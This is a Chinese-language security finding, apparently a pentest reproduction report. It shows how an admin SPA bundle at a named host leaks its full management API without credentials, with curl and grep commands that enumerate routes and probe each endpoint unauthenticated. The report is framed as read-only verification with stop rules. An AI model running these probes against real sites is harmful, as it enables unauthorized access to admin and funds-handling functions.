# 后台 SPA bundle 零凭据泄露全量管理 API 面

## 前置条件

- 零账号 / 零 Cookie / 零 Token；仅需目标公网可达。
- 必须直连：`curl -sk --noproxy '*'`（本机或平台 mitm 代理会改写/截断 JS，是最常见假阴性来源）。
- 桌面浏览器 UA。

## 复现步骤

### 1) 取入口页，确认是后台 SPA

```bash
curl -sk --noproxy '*' -D h1.txt -o idx.html "https://admin.hazewang.cn/"
# 判据：200 + text/html；页面标题/静态路径指向运营后台，HTML 内至少一个 <script src=".../assets/index.<hash>.js">
grep -oE '<script[^>]+src="[^"]+"' idx.html
```

### 2) 取主 bundle 并枚举路由

```bash
# 用上一步的 src 替换 <BUNDLE>
curl -sk --noproxy '*' -o app.js "https://admin.hazewang.cn<BUNDLE>"
grep -oE '"/[A-Za-z0-9_./{}$:-]+"' app.js | sort -u > routes.txt
```

判据：`routes.txt` 中出现管理面路径族，且能按业务归到四类——
卡台余额查询、发卡/CDK 发放、代理下单、手工加款（手工上分）。

异步路由常拆在 chunk 里：再从 `app.js` 里提取 `n.u=` / `import(` 映射，按 chunk 名批量拉取后再 grep，否则会漏。

### 3) 逐端点只读鉴权边界（只读，不做写操作）

```bash
while read -r p; do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' "https://admin.hazewang.cn$p")
  echo "$code $p"
done < routes.txt
```

判据分档：
- 401/403 → 鉴权在位，本条只定信息泄露；
- 200 且回业务 JSON → 升级为未授权访问，按 critical 重开并立即停手；
- 404/HTML 兜底 → 该路径是前端路由，不是后端 API，剔除。

## 常见失败原因

1. 走了代理或开了 TLS 中间人 → bundle 被改写、返回 000，误判"bundle 不存在"。
2. 只抓首页不抓 chunk → 路由定义在异步 chunk 内，清单严重不全。
3. 把"路由清单可见"直接写成"接口可未授权调用" —— 必须逐端点做无凭据/低权/高权三态。
4. 用 `grep '/api/'` 太窄 → 管理面可能用 `/admin/`、`/manage/`、`/v1/` 等前缀。

## 影响边界

本条坐实的是：后台构建产物与完整 API 契约零凭据可读。是否可实际调用、能否触达资金写面，须按第 3 步逐端点验证，未验证前不得宣称"已拿下后台"。